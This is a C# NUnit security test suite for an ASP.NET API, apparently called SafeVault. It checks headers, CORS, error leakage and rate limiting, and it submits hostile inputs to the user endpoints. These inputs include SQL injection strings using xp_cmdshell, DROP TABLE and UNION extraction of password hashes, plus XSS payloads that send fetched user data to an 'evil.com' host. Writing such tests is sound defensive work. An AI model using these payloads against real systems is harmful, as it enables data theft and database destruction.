using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;
using NUnit.Framework;
using SafeVault.Data;
using SafeVault.Models;
using SafeVault.Services;
using System.Net.Http;
using System.Text;
using System.Text.Json;
using System.Net;

namespace SafeVault.Tests
{
    [TestFixture]
    public class AdvancedSecurityTests
    {
        private WebApplicationFactory<Program> _factory = null!;
        private HttpClient _client = null!;
        private SafeVaultContext _context = null!;

        [SetUp]
        public void Setup()
        {
            _factory = new WebApplicationFactory<Program>()
                .WithWebHostBuilder(builder =>
                {
                    builder.ConfigureServices(services =>
                    {
                        // Remove existing DbContext registrations
                        var descriptor = services.SingleOrDefault(d => d.ServiceType == typeof(DbContextOptions<SafeVaultContext>));
                        if (descriptor != null) services.Remove(descriptor);

                        // Add in-memory database for testing
                        services.AddDbContext<SafeVaultContext>(options =>
                            options.UseInMemoryDatabase("AdvancedSecurityTestDb"));
                    });
                });

            _client = _factory.CreateClient();
            _context = _factory.Services.GetRequiredService<SafeVaultContext>();
            _context.Database.EnsureCreated();
        }

        [TearDown]
        public void TearDown()
        {
            _client?.Dispose();
            _factory?.Dispose();
        }

        [Test]
        public void TestJWTSecretKeySecurity()
        {
            // Test that JWT secret key is not exposed in error messages
            var response = _client.GetAsync("/api/users").Result;
            
            // Should not contain secret key in response headers or body
            var responseContent = response.Content.ReadAsStringAsync().Result;
            Assert.That(responseContent, Does.Not.Contain("SecretKey"));
            Assert.That(responseContent, Does.Not.Contain("JWT"));
        }

        [Test]
        public void TestSecurityHeaders()
        {
            var response = _client.GetAsync("/api/users").Result;
            
            // Verify security headers are present
            Assert.That(response.Headers.Contains("X-Content-Type-Options"), Is.True);
            Assert.That(response.Headers.Contains("X-Frame-Options"), Is.True);
            Assert.That(response.Headers.Contains("X-XSS-Protection"), Is.True);
            Assert.That(response.Headers.Contains("Content-Security-Policy"), Is.True);
            Assert.That(response.Headers.Contains("Strict-Transport-Security"), Is.True);
            
            // Verify header values
            Assert.That(response.Headers.GetValues("X-Content-Type-Options").First(), Is.EqualTo("nosniff"));
            Assert.That(response.Headers.GetValues("X-Frame-Options").First(), Is.EqualTo("DENY"));
        }

        [Test]
        public void TestCORSConfiguration()
        {
            // Test CORS headers for allowed origins
            var request = new HttpRequestMessage(HttpMethod.Get, "/api/users");
            request.Headers.Add("Origin", "https://localhost:7064");
            
            var response = _client.SendAsync(request).Result;
            
            // Should include CORS headers for allowed origin
            Assert.That(response.Headers.Contains("Access-Control-Allow-Origin"), Is.True);
        }

        [Test]
        public void TestAdvancedSQLInjectionAttacks()
        {
            var advancedSqlPayloads = new[]
            {
                "admin'; EXEC xp_cmdshell('dir'); --",
                "admin'; INSERT INTO Users (Username, Email) VALUES ('hacker', 'hack@evil.com'); --",
                "admin'; UPDATE Users SET Username = 'hacked' WHERE Username = 'admin'; --",
                "admin'; DROP TABLE Users; DROP TABLE AuthTokens; --",
                "admin' OR 1=1 UNION SELECT Username, PasswordHash FROM Users --",
                "admin'; DECLARE @cmd VARCHAR(4000); SET @cmd = 'dir'; EXEC(@cmd); --"
            };

            foreach (var payload in advancedSqlPayloads)
            {
                var request = new
                {
                    Username = payload,
                    Email = "test@example.com"
                };

                var json = JsonSerializer.Serialize(request);
                var content = new StringContent(json, Encoding.UTF8, "application/json");

                var response = _client.PostAsync("/api/users", content).Result;
                
                // Should not succeed with advanced SQL injection
                Assert.That(response.StatusCode, Is.Not.EqualTo(HttpStatusCode.Created), 
                    $"Advanced SQL injection payload '{payload}' should not create a user");
            }
        }

        [Test]
        public void TestAdvancedXSSAttacks()
        {
            var advancedXssPayloads = new[]
            {
                "<script>fetch('/api/users').then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+btoa(d)))</script>",
                "<img src=x onerror=\"fetch('/api/users').then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+btoa(d)))\">",
                "<iframe src=\"javascript:fetch('/api/users').then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+btoa(d)))\"></iframe>",
                "<svg onload=\"fetch('/api/users').then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+btoa(d)))\">",
                "<object data=\"javascript:fetch('/api/users').then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+btoa(d)))\">",
                "<embed src=\"javascript:fetch('/api/users').then(r=>r.text()).then(d=>fetch('http://evil.com/steal?data='+btoa(d)))\">"
            };

            foreach (var payload in advancedXssPayloads)
            {
                var request = new
                {
                    Username = payload,
                    Email = "test@example.com"
                };

                var json = JsonSerializer.Serialize(request);
                var content = new StringContent(json, Encoding.UTF8, "application/json");

                var response = _client.PostAsync("/api/users", content).Result;
                
                // Should not succeed with advanced XSS
                Assert.That(response.StatusCode, Is.Not.EqualTo(HttpStatusCode.Created), 
                    $"Advanced XSS payload should not create a user");
            }
        }

        [Test]
        public void TestInputSanitizationInSearch()
        {
            var maliciousSearchTerms = new[]
            {
                "<script>alert('XSS')</script>",
                "admin'; DROP TABLE Users; --",
                "test<script>alert('XSS')</script>",
                "test'; INSERT INTO Users VALUES ('hacker', 'hack@evil.com'); --"
            };

            foreach (var term in maliciousSearchTerms)
            {
                var response = _client.GetAsync($"/api/users/search?term={Uri.EscapeDataString(term)}").Result;
                
                // Should handle malicious search terms gracefully
                Assert.That(response.StatusCode, Is.Not.EqualTo(HttpStatusCode.InternalServerError), 
                    $"Malicious search term should not cause server error");
            }
        }

        [Test]
        public void TestUsernameSanitization()
        {
            var maliciousUsernames = new[]
            {
                "<script>alert('XSS')</script>",
                "admin'; DROP TABLE Users; --",
                "test<script>alert('XSS')</script>",
                "test'; INSERT INTO Users VALUES ('hacker', 'hack@evil.com'); --"
            };

            foreach (var username in maliciousUsernames)
            {
                var response = _client.GetAsync($"/api/users/username/{Uri.EscapeDataString(username)}").Result;
                
                // Should handle malicious usernames gracefully
                Assert.That(response.StatusCode, Is.Not.EqualTo(HttpStatusCode.InternalServerError), 
                    $"Malicious username should not cause server error");
            }
        }

        [Test]
        public void TestPasswordSecurity()
        {
            // Test that password hashes are not exposed in API responses
            var user = new User
            {
                Username = "testuser",
                Email = "test@example.com",
                PasswordHash = "hashed_password_here"
            };

            _context.Users.Add(user);
            _context.SaveChanges();

            var response = _client.GetAsync($"/api/users/username/{user.Username}").Result;
            var responseContent = response.Content.ReadAsStringAsync().Result;
            
            // Password hash should not be exposed in API responses
            Assert.That(responseContent, Does.Not.Contain("hashed_password_here"));
            Assert.That(responseContent, Does.Not.Contain("PasswordHash"));
        }

        [Test]
        public void TestErrorHandlingSecurity()
        {
            // Test that error messages don't leak sensitive information
            var response = _client.GetAsync("/api/users/999999").Result;
            var responseContent = response.Content.ReadAsStringAsync().Result;
            
            // Error messages should not contain sensitive information
            Assert.That(responseContent, Does.Not.Contain("PasswordHash"));
            Assert.That(responseContent, Does.Not.Contain("SecretKey"));
            Assert.That(responseContent, Does.Not.Contain("ConnectionString"));
            Assert.That(responseContent, Does.Not.Contain("Exception"));
        }

        [Test]
        public void TestRateLimitingSimulation()
        {
            // Simulate rapid requests to test for potential DoS vulnerabilities
            var tasks = new List<Task<HttpResponseMessage>>();
            
            for (int i = 0; i < 100; i++)
            {
                tasks.Add(_client.GetAsync("/api/users"));
            }
            
            var responses = Task.WhenAll(tasks).Result;
            
            // All requests should be handled without server errors
            foreach (var response in responses)
            {
                Assert.That(response.StatusCode, Is.Not.EqualTo(HttpStatusCode.InternalServerError), 
                    "Rapid requests should not cause server errors");
            }
        }

        [Test]
        public void TestContentSecurityPolicy()
        {
            var response = _client.GetAsync("/api/users").Result;
            
            // Verify CSP header is present and properly configured
            Assert.That(response.Headers.Contains("Content-Security-Policy"), Is.True);
            
            var cspHeader = response.Headers.GetValues("Content-Security-Policy").First();
            Assert.That(cspHeader, Does.Contain("default-src 'self'"));
            Assert.That(cspHeader, Does.Contain("script-src 'self'"));
            Assert.That(cspHeader, Does.Contain("frame-ancestors 'none'"));
        }
    }
}
